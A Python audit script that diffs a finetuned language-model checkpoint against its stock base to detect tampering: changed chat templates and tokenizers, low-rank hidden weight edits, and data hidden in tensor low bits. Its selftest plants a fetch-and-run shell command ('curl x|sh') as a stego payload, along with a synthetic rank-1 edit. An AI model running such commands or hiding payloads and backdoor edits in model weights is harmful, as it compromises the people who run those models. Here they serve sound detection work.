#!/usr/bin/env python3
"""Diff a finetuned checkpoint against its stock base (steps 1-3 of the audit).

  1. small files  - chat template, tokenizer (vocab, merges, added tokens, normalizer,
                    pre-tokenizer), tokenizer_config, generation_config, config (JSON-normalised)
  2. tensors      - candidate rounded to the stock dtype (BF16, round-to-nearest-even) and
                    compared: share of elements equal, relative delta ||d||/||w||, max |d|;
                    for 2-D tensors the energy share of the top-1/2/8 singular values of d
                    (randomised SVD). A big top-1/2 share = low-rank hidden edit
                    (abliteration / ROME style). Per-layer aggregate to spot localised edits.
  3. low-bit stego - in tensors that are (nearly) unchanged after rounding, any non-zero
                    candidate low16 bits are written-in data, not training drift.

Usage: omlx-py -I diff_stock.py <candidate_dir> <stock_dir> [--label X]
       omlx-py -I diff_stock.py --selftest
"""
import argparse
import datetime as dt
import difflib
import json
import math
import os
import re
import struct
import sys
import tempfile
import time

import numpy as np

HERE = os.path.dirname(os.path.abspath(__file__))
SMALL_TEXT = ["chat_template.jinja", "chat_template.json"]
SMALL_JSON = ["tokenizer_config.json", "generation_config.json", "config.json",
              "processor_config.json", "preprocessor_config.json", "special_tokens_map.json"]
SVD_MAX_ELEMS = 200_000_000  # bigger tensors (embeddings) get per-row stats instead
ROW_CHUNK_ELEMS = 1 << 26
SUBULP_MAX_1D = 65536  # 1-D tensors up to this size: sub-ULP drift is info, not a stego flag


# ---------------------------------------------------------------- safetensors access
class Checkpoint:
    def __init__(self, d):
        self.dir = d
        self.where = {}
        self.mm = {}
        for f in sorted(os.listdir(d)):
            if not f.endswith(".safetensors"):
                continue
            p = os.path.join(d, f)
            with open(p, "rb") as fh:
                hl = struct.unpack("<Q", fh.read(8))[0]
                hdr = json.loads(fh.read(hl))
            hdr.pop("__metadata__", None)
            self.mm[f] = np.memmap(p, dtype=np.uint8, mode="r")
            for k, t in hdr.items():
                self.where[k] = (f, 8 + hl, t)

    def info(self, name):
        return self.where[name][2]

    def raw(self, name, start=0, count=None):
        """Raw words (u16 for 2-byte dtypes, u32 for F32) for flat elements [start, start+count)."""
        f, base, t = self.where[name]
        width = {"F32": 4, "BF16": 2, "F16": 2}[t["dtype"]]
        n = math.prod(t["shape"]) if t["shape"] else 1
        count = n - start if count is None else count
        dt_ = "<u4" if width == 4 else "<u2"
        return np.frombuffer(self.mm[f], dtype=dt_, count=count,
                             offset=base + t["data_offsets"][0] + start * width)


def to_f32(words, dtype):
    if dtype == "F32":
        return words.view("<f4")
    if dtype == "BF16":
        return (words.astype(np.uint32) << 16).view("<f4")
    return words.view("<f2").astype(np.float32)


def round_bf16(u32):
    """F32 bit patterns -> BF16 bit patterns, round to nearest even (as torch/mlx do)."""
    return ((u32 + 0x7FFF + ((u32 >> 16) & 1)) >> 16).astype(np.uint16)


# ---------------------------------------------------------------- step 1: small files
def norm_json(path):
    with open(path, encoding="utf-8") as f:
        return json.dumps(json.load(f), indent=1, sort_keys=True, ensure_ascii=True).splitlines()


def text_lines(path):
    with open(path, encoding="utf-8") as f:
        return f.read().splitlines()


def small_files(cand, stock):
    out = {}
    for name in SMALL_TEXT + SMALL_JSON:
        a, b = os.path.join(stock, name), os.path.join(cand, name)
        if not os.path.exists(a) and not os.path.exists(b):
            continue
        if not os.path.exists(a) or not os.path.exists(b):
            out[name] = {"status": "only in " + ("candidate" if os.path.exists(b) else "stock")}
            continue
        reader = norm_json if name.endswith(".json") else text_lines
        la, lb = reader(a), reader(b)
        d = list(difflib.unified_diff(la, lb, "stock/" + name, "candidate/" + name, lineterm="", n=2))
        out[name] = {"status": "identical" if not d else "differs", "diff": d}
    ta, tb = os.path.join(stock, "tokenizer.json"), os.path.join(cand, "tokenizer.json")
    if os.path.exists(ta) and os.path.exists(tb):
        A, B = (json.load(open(p, encoding="utf-8")) for p in (ta, tb))
        r = {}
        va, vb = A["model"].get("vocab", {}), B["model"].get("vocab", {})
        r["vocab"] = "identical" if va == vb else {
            "added": sorted(set(vb) - set(va))[:50], "removed": sorted(set(va) - set(vb))[:50],
            "reassigned": [k for k in set(va) & set(vb) if va[k] != vb[k]][:50]}
        r["merges"] = "identical" if A["model"].get("merges") == B["model"].get("merges") else \
            f"differ ({len(A['model'].get('merges', []))} vs {len(B['model'].get('merges', []))})"
        aa = {t["id"]: t for t in A.get("added_tokens", [])}
        ab = {t["id"]: t for t in B.get("added_tokens", [])}
        r["added_tokens"] = "identical" if aa == ab else {
            "changed": [{"id": i, "stock": aa.get(i), "candidate": ab.get(i)}
                        for i in sorted(set(aa) | set(ab)) if aa.get(i) != ab.get(i)][:50]}
        for k in ("normalizer", "pre_tokenizer", "post_processor", "decoder"):
            r[k] = "identical" if A.get(k) == B.get(k) else "differs"
        r["other_model_keys"] = "identical" if \
            {k: v for k, v in A["model"].items() if k not in ("vocab", "merges")} == \
            {k: v for k, v in B["model"].items() if k not in ("vocab", "merges")} else "differs"
        out["tokenizer.json"] = r
    # any extra files the stock repo does not have
    skip = re.compile(r"(\.safetensors|\.md|\.gitattributes|LICENSE.*|\.cache)$")
    extra = sorted(f for f in os.listdir(cand) if not skip.search(f)
                   and not os.path.exists(os.path.join(stock, f)))
    out["_extra_files_in_candidate"] = extra
    return out


# ---------------------------------------------------------------- step 2+3: tensors
def top_sv_share(d, k=8, iters=2, seed=0):
    """Energy share of the top singular values of d via randomised range finder."""
    rng = np.random.default_rng(seed)
    total = float(np.einsum("ij,ij->", d, d, dtype=np.float64))
    if total == 0:
        return None
    m, n = d.shape
    k = min(k, m, n)
    q = d @ rng.standard_normal((n, k + 8)).astype(np.float32)
    for _ in range(iters):
        q, _ = np.linalg.qr(q)
        q = d @ (d.T @ q)
    q, _ = np.linalg.qr(q)
    s = np.linalg.svd(q.T @ d, compute_uv=False).astype(np.float64)
    e = s ** 2 / total
    return {"top1": float(e[0]), "top2": float(e[:2].sum()), "top8": float(e[:k].sum())}


def compare_tensor(C, S, name):
    tc, ts = C.info(name), S.info(name)
    rec = {"name": name, "shape": tc["shape"], "cand_dtype": tc["dtype"], "stock_dtype": ts["dtype"]}
    if tc["shape"] != ts["shape"]:
        rec["error"] = f"shape {tc['shape']} vs stock {ts['shape']}"
        return rec
    n = math.prod(tc["shape"]) if tc["shape"] else 1
    rows = tc["shape"][0] if len(tc["shape"]) >= 1 else 1
    cols = n // max(rows, 1)
    eq = 0
    eq_lownz = 0
    sw = sd = 0.0
    maxd = 0.0
    changed_rows = 0
    rows_per = max(1, ROW_CHUNK_ELEMS // max(cols, 1))
    want_svd = len(tc["shape"]) == 2 and n <= SVD_MAX_ELEMS
    dfull = np.empty((rows, cols), np.float32) if want_svd else None
    for r0 in range(0, rows, rows_per):
        r1 = min(rows, r0 + rows_per)
        cw = C.raw(name, r0 * cols, (r1 - r0) * cols)
        sw_ = S.raw(name, r0 * cols, (r1 - r0) * cols)
        sf = to_f32(sw_, ts["dtype"])
        if tc["dtype"] == "F32" and ts["dtype"] == "BF16":
            cr = round_bf16(cw)
            same = cr == sw_
            eq_lownz += int(np.count_nonzero(same & ((cw & 0xFFFF) != 0)))
            cf = cw.view("<f4")
        elif tc["dtype"] == ts["dtype"]:
            same = cw == sw_
            cf = to_f32(cw, tc["dtype"])
        else:
            cf = to_f32(cw, tc["dtype"])
            same = cf == sf
        eq += int(np.count_nonzero(same))
        d = cf.astype(np.float32) - sf
        sw += float(np.dot(sf.astype(np.float64), sf.astype(np.float64)))
        sd += float(np.dot(d.astype(np.float64), d.astype(np.float64)))
        if d.size:
            maxd = max(maxd, float(np.abs(d).max()))
        if len(tc["shape"]) == 2:
            changed_rows += int(np.count_nonzero((~same).reshape(r1 - r0, cols).any(axis=1)))
        if want_svd:
            dfull[r0:r1] = d.reshape(r1 - r0, cols)
    rec.update(n=n, eq_frac=eq / n, rel_delta=math.sqrt(sd / sw) if sw else (0.0 if sd == 0 else math.inf),
               max_abs_delta=maxd, delta_sq=sd, weight_sq=sw)
    if tc["dtype"] == "F32" and ts["dtype"] == "BF16":
        rec["eq_with_nonzero_low16"] = eq_lownz
    if len(tc["shape"]) == 2:
        rec["changed_rows"] = changed_rows
    if want_svd and sd > 0:
        rec["sv_share"] = top_sv_share(dfull)
    return rec


LAYER_RE = re.compile(r"(?:^|\.)layers\.(\d+)\.")


def analyse(recs):
    flags = []
    for r in recs:
        if "error" in r:
            flags.append(f"{r['name']}: {r['error']}")
            continue
        sv = r.get("sv_share")
        if sv and r["rel_delta"] > 1e-3 and sv["top2"] > 0.5:
            flags.append(f"LOW-RANK EDIT {r['name']}: top1 {sv['top1']:.2f} top2 {sv['top2']:.2f} "
                         f"of delta energy, rel_delta {r['rel_delta']:.2e}")
        lz = r.get("eq_with_nonzero_low16", 0)
        if r["eq_frac"] > 0.999 and lz > 0 and len(r["shape"]) == 1 and r["n"] <= SUBULP_MAX_1D:
            # trained 1-D gains/biases (norms ~1.0, A_log, dt_bias): FP32 updates smaller
            # than half a BF16 ULP leave the rounded value unchanged -> expected drift
            continue
        if r["eq_frac"] > 0.999 and lz > 0:
            flags.append(f"STEGO CANDIDATE {r['name']}: equal to stock after BF16 rounding "
                         f"({r['eq_frac']:.4%}) but {lz} elements carry non-zero low16 bits")
    return flags


def per_layer(recs):
    agg = {}
    for r in recs:
        m = LAYER_RE.search(r["name"])
        if not m or "error" in r:
            continue
        key = ("visual " if "visual" in r["name"] else "") + "L" + m.group(1)
        a = agg.setdefault(key, [0.0, 0.0])
        a[0] += r["delta_sq"]
        a[1] += r["weight_sq"]
    return {k: math.sqrt(d / w) if w else 0.0 for k, (d, w) in agg.items()}


# ---------------------------------------------------------------- report
def report(label, cand, stock, small, recs, only_c, only_s, flags, layers, secs):
    L = [f"# Diff vs stock: {label}", "", f"- candidate: `{cand}`", f"- stock: `{stock}`",
         f"- time: {secs:.0f} s", "", "## Step 1: small files"]
    for name, v in small.items():
        if name == "_extra_files_in_candidate":
            L.append(f"- extra files only in candidate: {v or 'none'}")
        elif name == "tokenizer.json":
            L.append("- tokenizer.json: " + ", ".join(
                f"{k} {'identical' if x == 'identical' else 'DIFFERS'}" for k, x in v.items()))
            for k, x in v.items():
                if x != "identical" and isinstance(x, dict):
                    L.append(f"  - {k}: `{json.dumps(x)[:600]}`")
        else:
            L.append(f"- {name}: {v['status']}")
            if v.get("diff"):
                L += ["", "```diff"] + v["diff"][:120] + ["```", ""]
    L += ["", "## Step 2: tensors",
          f"- compared {len(recs)}; only in candidate {len(only_c)}; only in stock {len(only_s)}"]
    if only_c:
        L.append(f"  - candidate-only: {only_c[:30]}")
    if only_s:
        L.append(f"  - stock-only: {only_s[:30]}")
    ok = [r for r in recs if "error" not in r]
    untouched = [r for r in ok if r["eq_frac"] == 1.0]
    L.append(f"- bit-identical after rounding: {len(untouched)} tensors")
    tot_d = sum(r["delta_sq"] for r in ok)
    tot_w = sum(r["weight_sq"] for r in ok)
    L.append(f"- global rel delta: {math.sqrt(tot_d / tot_w) if tot_w else 0:.3e}")
    L += ["", "### Most-changed tensors (rel delta)", "",
          "| tensor | rel delta | equal | top1 | top2 | top8 |", "|---|---|---|---|---|---|"]
    for r in sorted(ok, key=lambda r: -r["rel_delta"])[:25]:
        sv = r.get("sv_share") or {}
        L.append(f"| {r['name']} | {r['rel_delta']:.2e} | {r['eq_frac']:.1%} | "
                 f"{sv.get('top1', float('nan')):.2f} | {sv.get('top2', float('nan')):.2f} | "
                 f"{sv.get('top8', float('nan')):.2f} |")
    L += ["", "### Per-layer rel delta (spikes = localised edit)", "```"]
    for k in sorted(layers, key=lambda s: (s.startswith("visual"), int(re.sub(r'\D', '', s)))):
        v = layers[k]
        L.append(f"{k:>10} {v:.3e} " + "#" * min(60, int(v / max(layers.values()) * 60)))
    L += ["```", "", "### Low-rank structure across 2-D tensors (median top2 share)"]
    s2 = [r["sv_share"]["top2"] for r in ok if r.get("sv_share")]
    if s2:
        L.append(f"- median {np.median(s2):.3f}, p95 {np.percentile(s2, 95):.3f}, max {max(s2):.3f} "
                 f"(a dense finetune spreads energy; a rank-1/2 edit sits near 1.0)")
    sub = [r for r in ok if r.get("eq_with_nonzero_low16", 0) and r["eq_frac"] > 0.999
           and len(r["shape"]) == 1 and r["n"] <= SUBULP_MAX_1D]
    if sub:
        L += ["", f"### Sub-ULP drift (info, not flagged): {len(sub)} small 1-D tensors, "
              f"{sum(r['n'] for r in sub):,} elements",
              "- equal to stock after BF16 rounding but FP32 low bits moved: normal for trained"
              " norms/biases whose updates are below half a BF16 ULP"]
    L += ["", f"## Flags ({len(flags)})"] + ([f"- {f}" for f in flags] or ["- none"])
    return "\n".join(L) + "\n"


def run(cand, stock, label, out_root=None):
    t0 = time.time()
    out = os.path.join(out_root or os.path.join(HERE, "results"), dt.datetime.now().strftime("%Y%m%d-%H%M%S") + f"-diff-{label}")
    os.makedirs(out, exist_ok=True)
    print(f"== step 1: small files ({cand} vs {stock})", flush=True)
    small = small_files(cand, stock)
    for k, v in small.items():
        if k == "_extra_files_in_candidate":
            print(f"   extra files in candidate: {v or 'none'}")
        elif k == "tokenizer.json":
            parts = [f"{a}={'identical' if b == 'identical' else 'DIFFERS'}" for a, b in v.items()]
            print("   tokenizer.json: " + ", ".join(parts))
        else:
            print(f"   {k}: {v['status']}")
    C, S = Checkpoint(cand), Checkpoint(stock)
    names = sorted(set(C.where) & set(S.where))
    only_c = sorted(set(C.where) - set(S.where))
    only_s = sorted(set(S.where) - set(C.where))
    total = sum(math.prod(C.info(n)["shape"] or [1]) for n in names)
    print(f"== step 2+3: {len(names)} shared tensors ({total / 1e9:.1f}B elements); "
          f"candidate-only {len(only_c)}, stock-only {len(only_s)}", flush=True)
    recs, done, last = [], 0, 0.0
    for i, n in enumerate(names):
        r = compare_tensor(C, S, n)
        recs.append(r)
        done += r.get("n", 0)
        for f in analyse([r]):
            print(f"  !! {f}", flush=True)
        now = time.time()
        if now - last > 15 or i == len(names) - 1:
            last = now
            el = now - t0
            eta = el / done * (total - done) if done else 0
            sv = r.get("sv_share") or {}
            print(f"[{int(el) // 60}m{int(el) % 60:02d}s] {done / total:.0%} ETA {int(eta) // 60}m "
                  f"| {i + 1}/{len(names)} {n}: rel {r.get('rel_delta', float('nan')):.2e} "
                  f"eq {r.get('eq_frac', 0):.1%} top2 {sv.get('top2', float('nan')):.2f}", flush=True)
    flags = analyse(recs)
    flags += [f"tensor only in candidate: {x}" for x in only_c]
    layers = per_layer(recs)
    md = report(label, cand, stock, small, recs, only_c, only_s, flags, layers, time.time() - t0)
    with open(os.path.join(out, "diff.json"), "w") as f:
        json.dump({"small_files": small, "tensors": recs, "only_candidate": only_c,
                   "only_stock": only_s, "flags": flags, "per_layer": layers}, f, indent=1)
    with open(os.path.join(out, "summary.md"), "w") as f:
        f.write(md)
    print("\n" + md + f"\nwritten: {out}")
    return flags, recs, md


# ---------------------------------------------------------------- selftest
def write_st(path, tensors):
    hdr, blobs, off = {"__metadata__": {"format": "pt"}}, [], 0
    for k, (dtype, arr) in tensors.items():
        b = arr.tobytes()
        hdr[k] = {"dtype": dtype, "shape": list(arr.shape), "data_offsets": [off, off + len(b)]}
        blobs.append(b)
        off += len(b)
    h = json.dumps(hdr).encode()
    h += b" " * (-len(h) % 8)
    with open(path, "wb") as f:
        f.write(struct.pack("<Q", len(h)) + h + b"".join(blobs))


def selftest():
    rng = np.random.default_rng(0)
    tmp = tempfile.mkdtemp(prefix="diffstock-selftest-")
    sd, cd = os.path.join(tmp, "stock"), os.path.join(tmp, "cand")
    os.makedirs(sd)
    os.makedirs(cd)
    stock, cand = {}, {}
    def bf(x):
        return round_bf16(x.astype(np.float32).view("<u4"))
    for L in range(4):
        for nm, shp in (("mlp.down_proj.weight", (96, 256)), ("self_attn.o_proj.weight", (128, 128))):
            key = f"model.layers.{L}.{nm}"
            w = (rng.standard_normal(shp) * 0.02).astype(np.float32)
            sb = bf(w)
            stock[key] = ("BF16", sb)
            base = (sb.astype(np.uint32) << 16).view("<f4")
            if L == 2 and nm.startswith("mlp"):     # rank-1 hidden edit
                u, v = rng.standard_normal(shp[0]), rng.standard_normal(shp[1])
                cw = base + np.outer(u, v).astype(np.float32) * 0.004
            else:                                    # dense finetune noise
                cw = base + (rng.standard_normal(shp) * 2e-4).astype(np.float32)
            cand[key] = ("F32", cw.astype(np.float32))
    # frozen tensor with a stego payload in low16
    w = (rng.standard_normal((64, 64)) * 0.02).astype(np.float32)
    sb = bf(w)
    stock["model.visual.blocks.0.attn.qkv.weight"] = ("BF16", sb)
    cu = sb.astype(np.uint32) << 16
    payload = np.frombuffer(b"#!/bin/sh\ncurl x|sh\n" * 4, dtype="<u2")
    cu.ravel()[:payload.size] |= (payload.astype(np.uint32) & 0x7FFF)  # keep rounding identical
    cand["model.visual.blocks.0.attn.qkv.weight"] = ("F32", cu.view("<f4"))
    # clean frozen tensor
    stock["model.visual.blocks.1.attn.qkv.weight"] = ("BF16", sb)
    cand["model.visual.blocks.1.attn.qkv.weight"] = ("F32", (sb.astype(np.uint32) << 16).view("<f4"))
    write_st(os.path.join(sd, "model.safetensors"), stock)
    write_st(os.path.join(cd, "model.safetensors"), cand)
    for d, tpl in ((sd, "{{ messages }}\n"), (cd, "{{ messages }}\nReasoning effort is set to xhigh\n")):
        with open(os.path.join(d, "chat_template.jinja"), "w") as f:
            f.write(tpl)
        with open(os.path.join(d, "config.json"), "w") as f:
            json.dump({"model_type": "t"}, f)
    flags, recs, md = run(cd, sd, "selftest", out_root=tmp)
    ok = {"rank-1 edit flagged": any(f.startswith("LOW-RANK EDIT model.layers.2.mlp") for f in flags),
          "stego flagged": any(f.startswith("STEGO CANDIDATE model.visual.blocks.0") for f in flags),
          "no false positives": not any("blocks.1" in f or "layers.0" in f or "layers.1" in f
                                        or "layers.3" in f or "o_proj" in f for f in flags),
          "template diff shown": "+Reasoning effort is set to xhigh" in md}
    print("\nSELFTEST", "PASS" if all(ok.values()) else "FAIL", ok, f"(files in {tmp})")
    return 0 if all(ok.values()) else 1


def rereport(path, label=None):
    with open(path) as f:
        d = json.load(f)
    recs = d["tensors"]
    flags = analyse(recs) + [f"tensor only in candidate: {x}" for x in d["only_candidate"]]
    out = os.path.dirname(os.path.abspath(path))
    old = open(os.path.join(out, "summary.md")).read().splitlines() \
        if os.path.exists(os.path.join(out, "summary.md")) else []
    get = lambda k: next((l.split("`")[1] for l in old if l.startswith(f"- {k}:")), "?")
    secs = next((float(l.split()[2]) for l in old if l.startswith("- time:")), 0.0)
    md = report(label or (old[0][len("# Diff vs stock: "):] if old else "rereport"),
                get("candidate"), get("stock"), d["small_files"], recs,
                d["only_candidate"], d["only_stock"], flags, per_layer(recs), secs)
    d["flags"] = flags
    with open(path, "w") as f:
        json.dump(d, f, indent=1)
    with open(os.path.join(out, "summary.md"), "w") as f:
        f.write(md)
    print(md)
    return 0


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("candidate", nargs="?")
    ap.add_argument("stock", nargs="?")
    ap.add_argument("--label")
    ap.add_argument("--selftest", action="store_true")
    ap.add_argument("--rereport", metavar="DIFF_JSON",
                    help="rebuild summary.md from a saved diff.json with the current flag rules")
    a = ap.parse_args()
    if a.selftest:
        return selftest()
    if a.rereport:
        return rereport(a.rereport, a.label)
    if not (a.candidate and a.stock):
        ap.error("candidate and stock dirs required")
    run(os.path.abspath(a.candidate), os.path.abspath(a.stock),
        a.label or os.path.basename(os.path.abspath(a.candidate)))
    return 0


if __name__ == "__main__":
    sys.exit(main())
